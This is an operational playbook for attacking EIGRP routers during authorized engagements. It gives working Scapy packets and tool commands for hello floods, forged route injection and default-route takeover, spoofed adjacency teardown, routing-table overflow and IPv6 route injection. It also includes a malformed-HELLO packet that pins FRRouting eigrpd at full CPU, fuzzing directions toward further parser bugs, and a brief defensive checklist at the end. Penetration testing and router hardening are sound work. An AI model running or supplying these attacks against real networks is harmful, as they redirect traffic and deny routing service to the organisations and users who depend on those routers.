# EIGRP Attack Field Playbook

Operational notes for testing EIGRP-speaking routers and daemons in authorized engagements.

## Preconditions & Scope Gate

| Requirement | Detail |
|---|---|
| Authorization | Written scope naming the target AS, prefix space, and permitted techniques (route injection vs. DoS vs. parser fuzzing). |
| Layer 2 access | Must be on-path or able to send raw Ethernet frames. EIGRP is link-local; routed hops drop it. |
| Privilege | Root/capabilities for raw sockets and promiscuous capture: `CAP_NET_RAW`, `CAP_NET_ADMIN`. |
| Tooling | `scapy` (contrib layer `eigrp`), `nmap` (NSE), `tcpdump`, the `helloflooding.py` / `routeinject.py` / `relationshipnightmare.py` / `routingtableoverflow.py` scripts. |
| IOS specifics | Attacks assume classic/named IOS or IOS-XE EIGRP. Confirm `show eigrp neighbors` / `show run | section eigrp` on target. |
| IPv6 | EIGRPv6 is a distinct address family; a clean IPv4 side does not imply a clean IPv6 side. |
| DoS caveat | Hello floods, blackholes, and table overflows are availability-impacting. Get explicit written approval and a rollback path before running them. |
| Lab caveat | Parser-fuzzing payloads can pin the daemon at 100% CPU and force watchdog restarts. Use only against an authorized FRRouting 10.3.1 lab. |

## Passive Recon Before Injection

**When to use:** Always first. Determines AS number, K-values, auth mode, and the exact TLV profile your crafted packets must match.

1. Capture live EIGRP traffic on the target interface.
2. Extract, from the PARAMETER TLV (Type `0x0001`) of a HELLO or initial UPDATE: AS number, K1–K5, Hold Time.
3. Determine authentication mode in use: none, MD5, or HMAC-SHA-256. A passive capture tells you which AUTH TLV shape is present and therefore whether blind spoofing is realistic or whether you need key material first.
4. Record the neighbor source address, the interface/subnet where EIGRP is active, and the software/TLV profile (`SOFTWARE_VERSION`, `STUB`, `SEQUENCE`).
5. Note the IPv6 virtual router ID and link-local addressing if EIGRPv6 is present.

```bash
# Passive sniffing
sudo tcpdump -ni eth0 'ip proto 88 or ip6 proto 88'

# Quick discovery and route enumeration on IPv4
sudo nmap --script broadcast-eigrp-discovery

# If you already know the AS
sudo nmap --script broadcast-eigrp-discovery --script-args broadcast-eigrp-discovery.as=100
```

`broadcast-eigrp-discovery` sends a HELLO to `224.0.0.10` and parses returned UPDATE packets — useful for enumerating prefixes before intrusive injection.

## Protocol Facts That Govern Every Attack

| Fact | Operational consequence |
|---|---|
| EIGRP = IP protocol 88; multicast `224.0.0.10` (IPv4), `FF02::A` (IPv6) | Trivially detectable. Recon before touching anything. |
| Neighbors form only when K-values match | Basis of K-value mismatch disruption; mismatched K-values prevent adjacency. |
| PARAMETER TLV carries K-values + Hold Time | Passive capture yields the exact per-segment values to clone. |
| Reliable UPDATEs use seq/ack; SEQUENCE TLV orders delivery | A simple multicast replay will not complete a long-lived neighbor. |
| New neighbors sit in pending until they ACK a unicast INIT/NULL UPDATE | Multicast-HELLO replay alone is insufficient for a rogue adjacency that learns/poisons routes. |
| IPv6 next hop zeroed in route TLV → receiver uses IPv6 header source | Source spoofing and correct link-local addressing are critical in EIGRPv6. |

## Fake EIGRP Neighbors (Hello Flood)

**When to use:** Availability testing against a router's CPU; also to pressure the neighbor table.

**Preconditions:** Raw frame injection on the EIGRP segment; approved DoS window; target uses EIGRP with no authentication or accept of your AS.

1. Confirm the target's AS number and subnet from recon.
2. Flood HELLO packets sourced from the segment.
3. Monitor router CPU and neighbor count; stop immediately at agreed thresholds.

```bash
sudo python3 helloflooding.py --interface eth0 --as 1 --subnet 10.10.100.0/24
```

| Parameter | Meaning |
|---|---|
| `--interface` | Attacker interface (e.g. `eth0`) |
| `--as` | EIGRP autonomous system number (e.g. `1`) |
| `--subnet` | Subnet location (e.g. `10.10.100.0/24`) |

Variant: replay captured real EIGRP packets with spoofed source IPs to create phantom neighbors (CPU / neighbor-table pressure).

## EIGRP Blackhole (False Route Injection)

**When to use:** Traffic-redirection testing — prove that a forged route silently diverts traffic to a non-existent destination.

**Preconditions:** On-path; know target AS; target accepts the injected route (no auth mismatch).

1. Choose a victim prefix that is currently reachable and monitored by the target.
2. Inject a route that is more specific than the legitimate one, or an external candidate-default.
3. Verify on the target that the route is installed and the next hop points at you.

```bash
sudo python3 routeinject.py --interface eth0 --as 1 --src 10.10.100.50 --dst 172.16.100.140 --prefix 32
```

| Parameter | Meaning |
|---|---|
| `--interface` | Attacker interface |
| `--as` | EIGRP AS number |
| `--src` | Attacker source IP |
| `--dst` | Target subnet IP |
| `--prefix` | Mask/prefix length of the target subnet |

## Abusing K-Values (Relationship Disruption)

**When to use:** Persistent, low-volume disruption and forced reconvergence of the EIGRP domain.

**Preconditions:** The target's real K-values are known from capture; injected K-values must differ to break adjacency.

1. Capture the legitimate HELLO to read real K1–K5.
2. Inject HELLOs with altered K-values sourced from a legitimate router's address.
3. Watch adjacency state flap (INIT → stuck) and convergence churn.

```bash
sudo python3 relationshipnightmare.py --interface eth0 --as 1 --src 10.10.100.100
```

| Parameter | Meaning |
|---|---|
| `--interface` | Attacker interface |
| `--as` | EIGRP AS number |
| `--src` | IP address of a legitimate router to impersonate |

## Routing Table Overflow

**When to use:** Stress the target's CPU and RAM with a large volume of false routes.

**Preconditions:** Approved DoS window; no EIGRP stub restrictions or prefix limits on the target; capture baselines of route count and memory first.

1. Record baseline routing table size and router memory use.
2. Inject many false routes.
3. Track route count, CPU, RAM; abort on instability.

```bash
sudo python3 routingtableoverflow.py --interface eth0 --as 1 --src 10.10.100.50
```

| Parameter | Meaning |
|---|---|
| `--interface` | Attacker interface |
| `--as` | EIGRP AS number |
| `--src` | Attacker source IP |

## Goodbye / Peer Termination (Silent Adjacency Teardown)

**When to use:** You need a clean adjacency drop without the noise of a hello flood, or want convergence before Hold Time expires.

**Preconditions:** A legitimate HELLO captured (to clone software-version/TLV profile); real neighbor source IP; matching L2 profile; if authentication is enabled, the correct AUTH TLV must be present.

**Packet shape:** A HELLO whose PARAMETER TLV carries K-values set to `255`. Captures may decode it as Peer Termination or Goodbye depending on IOS/Wireshark version.

1. Capture a real HELLO from the neighbor.
2. Replace only the PARAMETER TLV, keeping the rest of the packet identical.
3. Set the source IP to the real neighbor (and match the L2 profile) — a mismatched source only produces noise, not a teardown.
4. If auth is on, inject the correct AUTH TLV as well.
5. Confirm on the target that the neighbor dropped.

```python
from scapy.all import *
load_contrib("eigrp")

sendp(Ether()/IP(src="10.10.100.1", dst="224.0.0.10") /
EIGRP(opcode=5, asn=1, seq=0, ack=0,
tlvlist=[EIGRPParam(k1=255, k2=255, k3=255,
k4=255, k5=255,
reserved=255, holdtime=15)]),
iface="eth0")
```

## Winning Path Selection

**When to use:** Your first injection was accepted but not preferred — this is how you make the forged route actually win.

| Lever | Rule |
|---|---|
| Prefix specificity | Prefer a more-specific route: a forged `/32` (or `/128` in IPv6) beats a legitimate broader route even when that broader route is static or summarized (longest-prefix match). |
| Route type | To become the default path, advertise an external candidate-default rather than flooding many unrelated prefixes. |
| Impersonation | Set the external-route fields so the advertisement reads as redistributed static/BGP/OSPF leakage instead of a raw internal route. |

1. Inject a `/32` (or `/128`) for a single victim host instead of replacing the whole `/24`.
2. If the goal is default-path takeover, advertise a candidate-default external route.
3. Tune `originrouter`, `originasn`, `tag`, `externalmetric`, `extprotocolid`, and `flags` to match the segment's redistribution profile.
4. Verify the installed route on the target with `show ip route` / `show ipv6 route` before drawing conclusions.

```python
sendp(Ether()/IP(src="192.168.1.248", dst="224.0.0.10") /
EIGRP(opcode="Update", asn=100,
tlvlist=[EIGRPExtRoute(dst="0.0.0.0", prefixlen=0,
nexthop="192.168.1.248",
originrouter="192.168.1.248",
flags="candidate-default")]))
```

## Scapy Route Injection (IPv4)

**When to use:** Fine-grained control over injected routes, metrics, and TLV content.

**Preconditions:** Scapy with the EIGRP contrib layer available; on-path; AS known.

1. Build an EIGRP UPDATE with `EIGRPIntRoute` TLV.
2. Tune `delay`, `bandwidth`, `mtu`, `hopcount`, `reliability`, `load`, and `prefixlen` to look plausible for the segment — defaults may install but not be preferred.
3. If you need a persistent rogue neighbor rather than a one-shot route, also drive the INIT/NULL UPDATE exchange and the SEQUENCE/ack handling.

```python
from scapy.all import *
load_contrib("eigrp")

sendp(Ether()/IP(src="192.168.1.248", dst="224.0.0.10") /
EIGRP(opcode="Update", asn=100, seq=0, ack=0,
tlvlist=[EIGRPIntRoute(dst="192.168.100.0",
nexthop="192.168.1.248")]))
```

**Higher-fidelity primitives available in the contrib layer:**

| Primitive | Purpose |
|---|---|
| `EIGRPAuthData` | Authenticated adjacencies |
| `EIGRPSeq` | Sequence / conditional-receive handling |
| `EIGRPNms` | Tracking next multicast sequence during reliable delivery |
| `EIGRPStub` | Mirror observed STUB behavior |
| `EIGRPv6IntRoute` / `EIGRPv6ExtRoute` | IPv6 route injection |

## EIGRP for IPv6

**When to use:** The IPv4 side looks clean but the segment is dual-stack.

**Preconditions:** EIGRP IPv6 address family configured on the target (named mode: `address-family ipv6 ...` / `af-interface`; legacy syntax differs); capture the virtual router ID and link-local addresses; supply the correct AUTH TLV (named-mode IOS documents HMAC-SHA-256 for IPv6 address families).

1. Capture EIGRPv6 traffic to extract the virtual router ID and link-local next-hop.
2. Inject an IPv6 UPDATE with `EIGRPv6IntRoute`.
3. Do not zero the IPv6 next hop unless you want the receiver to fall back to the IPv6 header source.

```python
from scapy.all import *
load_contrib("eigrp")

send(IPv6(src="fe80::250:56ff:feaa:1111", dst="ff02::a") /
EIGRP(opcode="Update", asn=100, seq=0, ack=0,
tlvlist=[EIGRPv6IntRoute(dst="2001:db8:dead:beef::",
prefixlen=64,
nexthop="fe80::250:56ff:feaa:1111")]),
iface="eth0")
```

## Authentication Recon

**When to use:** Before any blind spoof — determines whether you need key material.

| Mode | Notes |
|---|---|
| None | Spoofing/injection is straightforward. |
| MD5 | AUTH TLV carries MD5 auth data; blind spoof will not form adjacency. |
| HMAC-SHA-256 | Named-mode IOS `authentication mode hmac-sha-256 ...`; AUTH TLV carries SHA2-256 data. |

1. Inspect the AUTH TLV in a passive capture to classify the mode.
2. If keyed, obtain the key from the engagement scope (config access) before attempting adjacency work.
3. Re-verify the TLV shape for IPv6 — the keying and TLV layout differ per address family.

## EIGRP Parser Fuzzing

**When to use:** Isolated lab testing of the routing daemon's decoder (FRRouting `eigrpd`, or equivalent) — not route poisoning.

**Preconditions:** Authorized FRRouting 10.3.1 lab only; the affected daemon's watchdog may repeatedly restart it; keep a terminal ready for `vtysh`.

**Mutation classes:**

| Class | Change |
|---|---|
| TLV length mismatch | Keep version/opcode/AS/shape; declare a TLV length shorter or longer than the actual data. |
| Trailing/extra TLVs | Append bytes after a nominally complete TLV; add a second TLV with lengths 0, 1, 3, 4, or longer than the remaining packet. |
| Truncated route prefix | Vary/truncate route-prefix data in route-bearing UPDATEs. |
| Checksum discipline | Recompute the EIGRP Internet checksum after every mutation — otherwise early checksum rejection blocks most parser paths. |

1. Seed the corpus from real captured EIGRP traces: infer the EIGRP header, Internet checksum, and the two-byte Type/Length fields.
2. Mutate TLV values while keeping enough of the packet valid to reach deeper parsing paths.
3. Structure-aware inputs exercise more HELLO/TLV processing code than random mutations.
4. Monitor `eigrpd`, `watchfrr`, `vtysh`, CPU usage, and assertion/core logs.
5. Minimize any crashing input to distinguish adjacency failure from parser hang or daemon restart.

**Known malformed-HELLO seed (lab only):**

```python
import socket, struct

dst = "10.12.0.1"
header = struct.pack("!BBHHII4sH", 2, 5, 0, 0, 0, 0, b"\x01" * 4, 1)
tlv = struct.pack("!HH", 0x0001, 0x0010) + b"\x00" * 20

s = socket.socket(socket.AF_INET, socket.SOCK_RAW, 88)
s.sendto(header + tlv, (dst, 0))
```

Failure mode: a HELLO TLV declaring 16 bytes while carrying extra zero bytes is parsed as another zero-length TLV; the parser offset does not advance, one packet pins `eigrpd` near 100% CPU and makes `vtysh` unresponsive. Fixed by rejecting too-short, too-long, and zero-length HELLO TLVs, merged into main and stable/10.4 and stable/10.3 branches.

**Adjacent attack surface:** out-of-bounds stream reads and assertions in `stream_getc()`, `masklen2ip()`, and `eigrp_fsm_event_nq_fcn()` — malformed route-bearing UPDATE TLVs are a worthwhile corpus alongside HELLOs.

## Defensive Validation Checklist

| Control | Verification |
|---|---|
| Filtering | Restrict IP protocol 88 to expected routing links only; drop it elsewhere. |
| Authentication | Enable MD5 or HMAC-SHA-256 on all EIGRP interfaces/neighbors. |
| Monitoring | Alert on `eigrpd` restarts, sustained CPU use, repeated malformed-TLV log entries. |
| Re-test cadence | Repeat parser testing after every upgrade — auth and packet filtering do not substitute for bounds and progress checks inside the decoder. |

## Auxiliary Tooling

| Tool | Use |
|---|---|
| `scapy.contrib.eigrp` | Packet construction for all injection and teardown techniques. |
| Nmap NSE `eigrp` library | Parsing/generating a subset of EIGRP packets; scriptable enumeration. |
| `broadcast-eigrp-discovery` NSE | Prefix discovery via HELLO → UPDATE exchange. |
| Routopsy (FRRouting + Scapy lab) | Virtual-router attack lab; DRP techniques adaptable to EIGRP. |
| `eigrp-many-fake-neighbors` style scripts | Sniff-and-replay with spoofed source IPs for phantom neighbors. |
